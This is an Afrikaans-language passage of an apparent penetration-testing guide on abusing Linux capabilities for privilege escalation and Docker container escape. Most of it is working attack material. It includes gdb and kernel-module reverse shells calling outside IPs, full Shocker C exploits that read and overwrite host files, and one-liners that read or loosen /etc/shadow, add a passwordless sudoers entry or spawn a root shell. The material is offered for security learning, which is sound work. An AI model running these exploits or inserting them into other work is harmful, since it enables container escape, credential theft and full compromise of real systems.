**Voorbeeld met omgewing (Docker-ontsnapping) – Nog ’n gdb-misbruik**

As **GDB** geïnstalleer is (of jy dit byvoorbeeld met `apk add gdb` of `apt install gdb` kan installeer), kan jy **’n sigbare gasheerproses ontfout** en dit die `system`-funksie laat aanroep. Dit vereis effektiewe `CAP_SYS_PTRACE` in die teiken se gebruikersnaamruimte en sigbaarheid van die gasheer se PID’s; dit vereis **nie** `CAP_SYS_ADMIN` nie. Yama, ’n toestand waarin daar nie geheuestortings gemaak kan word nie, seccomp en LSM-beleid kan steeds die hegting blokkeer.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

Jy sal nie die uitvoer van die opdrag kan sien nie, maar dit sal deur daardie proses uitgevoer word (dus kry ’n omgekeerde dop).

> [!WARNING]
> As jy die fout "No symbol "system" in current context." kry, kyk na die vorige voorbeeld waar ’n shellcode via gdb in ’n program gelaai word.

**Voorbeeld met omgewing (Docker-ontsnapping) - Shellcode-inspuiting**

Jy kan die geaktiveerde vermoëns binne die Docker-houer nagaan met:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

Lys **prosesse** wat op die **gasheer** loop `ps -eaf`

1. Kry die **argitektuur** `uname -m`
2. Vind ’n **shellcode** vir die argitektuur ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. Vind ’n **program** om die **shellcode** in ’n proses se geheue te **spuit** ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. **Wysig** die **shellcode** in die program en **kompileer** dit `gcc inject.c -o inject`
5. **Spuit** dit in en kry jou **dop**: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** stel ’n proses in staat om **kernmodules te laai en te ontlaai (`init_module(2)`-, `finit_module(2)`- en `delete_module(2)`-stelseloproepe)**, wat direkte toegang tot die kern se kernbedrywighede bied. Hierdie vermoë hou ernstige sekuriteitsrisiko’s in, want die laai van ’n module kan die kern se gedrag verander en isolasiegrense moontlik omseil.<sup>[[6]](#references)[[14]](#references)</sup>
In ’n gewone Linux-houer met wortelregte, teiken dit die **gedeelde gasheerkern** en is dit dus ’n direkte ontsnapping. Die vermoë moet effektief wees in die aanvanklike gebruikersnaamruimte, omdat die laai van modules nie naamruimte-geïsoleer is nie. ’n Gebruikersruimte-kern- of VM-geïsoleerde looptydomgewing soos gVisor, Kata of Hyper-V verander watter kernsgrens bereikbaar is. Die laai van modules kan steeds geblokkeer word deur `modules_disabled`, kernsluiting, handtekeningafdwinging, seccomp of ’n LSM.<sup>[[14]](#references)</sup>

**Voorbeeld met ’n binêre lêer**

In die volgende voorbeeld het die binêre lêer **`python`** hierdie vermoë.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

By verstek kyk die **`modprobe`** -opdrag vir afhanklikheidslyste en kaartlêers in die gids **`/lib/modules/$(uname -r)`**.\
Om dit te misbruik, kom ons skep ’n vals **lib/modules** -gids:

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

Kompileer dan die kernmodule (jy kan 2 voorbeelde hieronder vind) en kopieer dit **na hierdie gids** :

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

Voer ten slotte die nodige Python-kode uit om hierdie kernmodule te laai:

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**Voorbeeld 2 met ’n binêre lêer**

In die volgende voorbeeld het die binêre lêer **`kmod`** hierdie vermoë.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

Wat beteken dat dit moontlik is om die opdrag **`insmod`** te gebruik om ’n kernmodule in te voeg. Volg die voorbeeld hieronder om hierdie voorreg te misbruik en ’n **omgekeerde dop** te kry.

**Voorbeeld met omgewing (Docker-uitbreking)**

Jy kan die geaktiveerde vermoëns binne die Docker-houer nagaan met:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

In die vorige uitvoer kan jy sien dat die **SYS_MODULE** -vermoë geaktiveer is.<sup>[[14]](#references)</sup>

**Skep** die **kernmodule** wat ’n omgekeerde dop gaan uitvoer, asook die **Makefile** om dit te **bou** :

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Die leë karakter voor elke make-woord in die Makefile **moet ’n tab wees, nie spasies nie**!

Voer `make` uit om dit te bou.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

Begin laastens `nc` binne ’n dop, en **laai die module** vanuit ’n ander dop; dan sal jy die dop in die nc-proses ontvang:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**Die kode vir hierdie tegniek is gekopieer uit die laboratorium "Abusing SYS_MODULE Capability" van** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

Nog ’n voorbeeld van hierdie tegniek kan gevind word by [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) stel ’n proses in staat om **toestemmingskontroles vir die lees van lêers en vir die lees en uitvoer van gidse te omseil**. Dit magtig ook `open_by_handle_at(2)`, wat ’n geldige lêerhandvatsel interpreteer relatief tot ’n monteerpunt-lêerbeskrywer vir dieselfde gemonteerde lêerstelsel. Dit stel nie outomaties elke lêer buite die proses se monteernaamruimte bloot nie. Om met ’n lêerhandvatsel uit te breek, is ook ’n gasheerverwysing na die lêerstelsel, geldige of opspoorbare handvatsels, ’n versoenbare lêerstelsel- en berginguitleg, en die afwesigheid van ’n blokkasie deur die looptyd-omgewing of LSM nodig. Die historiese Docker-tegniek “Shocker” het so ’n kombinasie in kwesbare uitlegte gedemonstreer, soos [hier](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3) ontleed.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**Dit beteken dat jy toestemmingskontroles vir die lees van lêers en vir die lees/uitvoer van gidse kan omseil**.<sup>[[14]](#references)</sup>

Vir ’n **pasgemaakte uitvoerbare lêer** met hierdie vermoë, ondersoek wat dit lees en aan die oproeper terugstuur. ’n Lêerskandeerder wat ’n pad na ’n beskermde lêer en ’n voorvoegsellengte, albei deur die oproeper gekies, aanvaar en dan ’n volledige digest van daardie voorvoegsel openbaar, kan as ’n lêerlees-orakel dien: nadat die eerste `n-1` grepe herwin is, vergelyk kandidaat-digests vir elke moontlike volgende greep met die helper se digest vir lengte `n`. Dit hang nie daarvan af dat ’n kriptografiese botsing gevind word of dat MD5 spesifiek gebruik word nie; dit hang af van herhaalde navrae met gekose lengtes en sigbare, deterministiese digests. ’n Digest van die hele lêer sonder beheer oor die voorvoegsel bewys nie dieselfde metode nie. Bevestig dat die oproeper die helper kan uitvoer, dat die lêervermoë van krag word, dat die gekose pad in sy monteernaamruimte bereikbaar is en dat die invoer-/uitvoerwerking inderdaad bestaan. Moenie ’n onbekende helper met verhoogde voorregte laat loop net om dit tydens passiewe inventarisering te toets nie.

**Voorbeeld met ’n binêre lêer**

Die binêre lêer kan lêers lees waartoe dit in sy naamruimtes toegang het. As ’n lêer soos `tar` dus hierdie vermoë het, kan dit die shadow-lêer lees:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**Voorbeeld met binary2**

Kom ons neem in hierdie geval aan dat die **`python`** -binêre lêer hierdie vermoë het. Om die wortellêers te lys, kan jy die volgende doen:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

En om ’n lêer te lees, kan jy die volgende doen:

```python
print(open("/etc/shadow", "r").read())
```

**Voorbeeld in ’n omgewing (Docker-uitbreking)**

Jy kan die geaktiveerde vermoëns binne die Docker-houer nagaan met `capsh --print`.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

In die vorige uitvoer kan jy sien dat die **DAC_READ_SEARCH** -vermoë geaktiveer is. Dit omseil DAC-kontroles vir lees- en soektoegang en laat `open_by_handle_at(2)` toe; dit is nie op sigself ’n vermoë om prosesse te ontfout nie.<sup>[[14]](#references)</sup>

Jy kan lees hoe die volgende uitbuiting werk by [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3), maar kortliks: **CAP_DAC_READ_SEARCH** laat jou toe om deur die lêerstelsel te navigeer sonder toestemmingkontroles en laat `open_by_handle_at(2)` toe; dit kan lêers blootstel wat deur ander prosesse oopgemaak is wanneer die betrokke naamruimtes en aankoppelings bereikbaar is.<sup>[[13]](#references)[[14]](#references)</sup>

Die oorspronklike uitbuiting wat hierdie toestemmings misbruik om lêers van die gasheer af te lees, is hier beskikbaar: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c); die volgende is ’n **aangepaste weergawe waarmee jy die lêer wat gelees moet word as die eerste argument kan deurgee en die resultaat na ’n lêer kan wegskryf**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> Die uitbuiting moet ’n wyser vind na iets wat op die gasheer aangekoppel is. Die oorspronklike uitbuiting het die lêer /.dockerinit gebruik, en hierdie aangepaste weergawe gebruik /etc/hostname. As die uitbuiting nie werk nie, moet jy dalk ’n ander lêer instel. Om ’n lêer te vind wat op die gasheer aangekoppel is, voer eenvoudig die mount-opdrag uit:

![CAP SYS MODULE - CAP DAC READ SEARCH: Die uitbuiting moet ’n wyser vind na iets wat op die gasheer aangekoppel is. Die oorspronklike uitbuiting het die lêer /.dockerinit gebruik, en hierdie aangepaste weergawe gebruik...](<../../images/image (407) (1).png>)

**Die kode vir hierdie tegniek is gekopieer uit die laboratorium “Abusing DAC_READ_SEARCH Capability” by** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**Hierdie vermoë omseil toestemmingskontroles vir lees en skryf van lêers en die meeste uitvoerkontroles**; om ’n gewone lêer uit te voer, moet minstens een uitvoerbis steeds gestel wees. Dit oorheers nie ’n leesalleen-aankoppeling, ’n onveranderlike toestand of ’n LSM-weiering nie.<sup>[[14]](#references)</sup>

Soek na lêers wat leesbaar of skryfbaar word deur lidmaatskap van ’n bevoorregte groep; die bruikbare teikens hang af van die teiken se eienaarskap en modusbisse.<sup>[[14]](#references)</sup>

**Voorbeeld met ’n binêre lêer**

In hierdie voorbeeld het vim hierdie vermoë, dus kan jy enige lêer wysig, soos _passwd_, _sudoers_ of _shadow_:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**Voorbeeld met binêre lêer 2**

In hierdie voorbeeld het die **`python`** -binêre lêer hierdie vermoë. Jy kan Python gebruik om enige lêer te vervang:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**Voorbeeld met omgewing + CAP_DAC_READ_SEARCH (Docker-uitbreking)**

`CAP_DAC_READ_SEARCH` laat `open_by_handle_at(2)` toe, maar **omseil nie** skryftoestemmingkontroles nie. Om via ’n opgeloste handvatsel te skryf, vereis ook skryftoegang vir die proses se effektiewe lêerstelsel-UID/GID of ACL, of `CAP_DAC_OVERRIDE`. Die lêerstelselverwysing wat relevant is vir die gasheer, ondersteunde lêerhandvatsels, ’n skryfbare aankoppeling en die looptyd-/LSM-beleid moet ook die bewerking toelaat. Kontroleer die effektiewe vermoëns en identiteit; geen van die vermoëns alleen bewys dat ’n gasheerteiken skryfbaar is nie. Sien [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) en [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html).<sup>[[14]](#references)[[26]](#references)</sup>

Lees eerstens die vorige afdeling oor [**misbruik van die DAC_READ_SEARCH-vermoë om willekeurige lêers**](linux-capabilities.md#cap_dac_read_search) van die gasheer te lees en **stel** die uitbuiting saam.\
Die volgende historiese voorbeeld probeer om ’n opgeloste lêer met `O_RDWR` oop te maak; dit slaag slegs wanneer die voorafgaande voorwaardes vir die lêerstelsel en skryftoestemming geld:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Om uit die Docker-houer te ontsnap, kan jy die lêers `/etc/shadow` en `/etc/passwd` van die gasheer **aflaai** , ’n **nuwe gebruiker** daarby **voeg** , en gebruik **`shocker_write`** om hulle te oorskryf. Kry dan **toegang** via **ssh**.

**Die kode vir hierdie tegniek is gekopieer uit die laboratorium oor "Misbruik van die DAC_OVERRIDE-vermoë" van** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**Hierdie vermoë stel ’n proses in staat om die eienaarskap van lêers te verander**.<sup>[[14]](#references)</sup>

**Voorbeeld met ’n binêre lêer**

Gestel die **`python`** -binêre lêer het hierdie vermoë; jy kan die eienaar van ’n lêer soos **`shadow`** verander en dan die gevolglike toegang gebruik om dit te wysig indien ander toestemmings dit toelaat:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

Of met die **`ruby`** -binêre lêer wat hierdie vermoë het:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**Hierdie vermoë omseil eienaarskapkontroles vir baie lêerbewerkings, insluitend die verandering van toestemmings**.<sup>[[14]](#references)</sup>

**Voorbeeld met ’n binêre lêer**

As Python hierdie vermoë het, kan jy die toestemmings van die shadow-lêer wysig, die **root-wagwoord verander** en voorregte eskaleer:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**Hierdie vermoë stel ’n proses in staat om sy effektiewe gebruiker-ID te verander, onderhewig aan die geloofsbrief- en vermoëreëls wat deur die kern afgedwing word**.<sup>[[14]](#references)</sup>

**Voorbeeld met ’n binêre lêer**

As Python hierdie **vermoë** het, kan jy dit baie maklik misbruik om voorregte tot root te eskaleer:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**Nog ’n manier:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

Vir ’n **pasgemaakte** uitvoerbare lêer met effektiewe `CAP_SETUID`, ondersoek die kodepad wat bereikbaar is, eerder as om aan te neem dat die vermoë alleen ’n dop toestaan. Teks wat deur die aanroeper beheer word en as die *formaatstring* aan [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html) deurgegee word, kan prosesgeheue blootlê of verander; ’n bruikbare voorregte-oorgang hang steeds af van ’n kwesbare aanroep, beheerbare invoer en ’n latere handeling ná `setuid(0)`. As daardie handeling ’n eksterne hulpprogram volgens naam begin, moet jy die effektiewe identiteit by die aanvang, die werklike `PATH` en of ’n vroeër gids waarna gesoek word, deur die aanroeper geskryf en deurkruis kan word, verifieer. ’n Oneffektiewe lêervermoë, `no_new_privs`, ’n vaste, vertroude pad na ’n hulpprogram of ’n onbereikbare vertakking verander die uitkoms. Ondersoek die binêre lêer of beskikbare bronkode vanlyn; moenie tydens roetine-opname ’n verdagte bevoorregte hulpprogram uitvoer nie.

## CAP_SETGID

**Hierdie vermoë stel ’n proses in staat om sy effektiewe groep-ID te verander, onderhewig aan die geloofsbrief- en vermoëreëls wat deur die kern afgedwing word**.<sup>[[14]](#references)</sup>

Daar is baie lêers wat jy kan **oorheers om voorregte te eskaleer,** [**jy kan hier idees kry**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**Voorbeeld met binêre lêer**

In hierdie geval moet jy soek na interessante lêers wat ’n groep kan lees, omdat jy enige groep kan naboots:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

Sodra jy ’n lêer gevind het wat jy kan misbruik (deur dit te lees of te skryf) om voorregte te eskaleer, kan jy **’n dop kry wat die interessante groep naboots** met:

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

In hierdie geval is die groep shadow nageboots, sodat jy die lêer `/etc/shadow` kan lees:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>Gekombineerde ketting: CAP_SETGID + CAP_CHOWN

Wanneer albei vermoëns in dieselfde hulptoepassing beskikbaar is, is ’n praktiese ketting:

1. Skakel EGID oor na `shadow` (of ’n ander bevoorregte groep).
2. Gebruik `chown` op `/etc/shadow` om jou UID in te stel terwyl die groep `shadow` behoue bly.
3. Lees ’n teiken-hash en kraak dit of beweeg lateraal.

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

So hoef jy nie direk volle root-toegang te verkry nie, en dit is dikwels genoeg om via hergebruik van aanmeldbewyse lateraal te beweeg.

As **docker** geïnstalleer is, kan jy die **docker-groep** **naboots** en dit misbruik om met die [**docker-sok** te kommunikeer en voorregte te eskaleer](#writable-docker-socket).

## CAP_SETFCAP

**Hierdie vermoë laat ’n proses toe om lêervermoëns in te stel**.<sup>[[14]](#references)</sup>

**Voorbeeld met binêre lêer**

As Python hierdie **vermoë** het, kan jy dit baie maklik misbruik om voorregte tot root te eskaleer:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> ’n Nuutgeskrewe stel lêervermoëns vervang die vorige stel; as die hulptoepassing daarna met slegs die nuwe vermoëns uitgevoer word, behou dit moontlik nie meer `CAP_SETFCAP` om ’n ander lêer by te werk nie.<sup>[[14]](#references)[[25]](#references)</sup>

